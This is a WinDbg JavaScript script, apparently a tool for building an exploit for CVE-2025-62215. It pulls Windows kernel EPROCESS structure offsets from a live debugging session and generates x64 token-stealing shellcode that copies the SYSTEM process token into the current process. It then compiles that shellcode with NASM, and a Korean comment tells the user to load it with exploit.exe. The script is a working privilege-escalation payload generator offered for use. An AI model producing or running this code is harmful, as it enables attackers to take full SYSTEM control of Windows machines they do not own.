// WinDbg JS Script: AutoGenerator.js v3.5
"use strict";

function initializeScript() {
    return [new host.apiVersionSupport(1, 3)];
}

var CONFIG = {
    saveDir: "C:\\exploit\\",
    asmPath: "C:\\exploit\\shellcode.asm",
    binPath: "C:\\exploit\\shellcode.bin",
    nasmPath: "nasm.exe" // 환경변수 미등록 시 전체 경로 입력
};

function invokeScript() {
    var hostLog = host.diagnostics.debugLog;
    hostLog("\n==========================================\n");
    hostLog("   CVE-2025-62215 EXPLOIT GENERATOR v3.5  \n");
    hostLog("==========================================\n");
    hostLog(" 1. [option1] Generate shellcode.asm \n");
    hostLog(" 2. [option2] Compile to shellcode.bin \n");
    hostLog(" Q. Quit \n");
    hostLog("==========================================\n");
}

function option1() {
    var Control = host.namespace.Debugger.Utility.Control;
    var FileSystem = host.namespace.Debugger.Utility.FileSystem;
    var hostLog = host.diagnostics.debugLog;

    Control.ExecuteCommand(".reload");
    function getOffset(struct, field) {
        var out = Control.ExecuteCommand("dt " + struct + " " + field).First();
        var match = out.match(/\+0x([0-9a-fA-F]+)/);
        return match ? "0x" + match[1] : "UNKNOWN";
    }

    var offPid = getOffset("nt!_EPROCESS", "UniqueProcessId");
    var offLink = getOffset("nt!_EPROCESS", "ActiveProcessLinks");
    var offToken = getOffset("nt!_EPROCESS", "Token");

    var asm = "; AUTO-GENERATED\n[BITS 64]\nstart:\n    mov rax, [gs:0x188]\n    mov rax, [rax + 0xb8]\n    mov r8, rax\n    mov r9, [rax + " + offLink + "]\n    sub r9, " + offLink + "\nfind_sys:\n    mov rdx, [r9 + " + offPid + "]\n    cmp rdx, 0x04\n    je found\n    mov r9, [r9 + " + offLink + "]\n    sub r9, " + offLink + "\n    jmp find_sys\nfound:\n    mov rax, [r9 + " + offToken + "]\n    and al, 0xf0\n    mov [r8 + " + offToken + "], rax\n    ret\n";

    try {
        var file = FileSystem.CreateFile(CONFIG.asmPath);
        var tw = FileSystem.CreateTextWriter(file);
        tw.WriteLine(asm);
        file.Close();
        hostLog("[+] SUCCESS: ASM created. Next -> option2()\n");
    } catch(e) { hostLog("[!] Error: " + e + "\n"); }
}

function option2() {
    var Control = host.namespace.Debugger.Utility.Control;
    var hostLog = host.diagnostics.debugLog;
    var cmd = ".shell " + CONFIG.nasmPath + " -f bin " + CONFIG.asmPath + " -o " + CONFIG.binPath;
    try {
        Control.ExecuteCommand(cmd);
        hostLog("[+] SUCCESS: " + CONFIG.binPath + " generated!\n");
        hostLog("[*] exploit.exe를 실행하여 이 바이너리를 로드하십시오.\n");
    } catch(e) { hostLog("[!] Compile failed.\n"); }
}
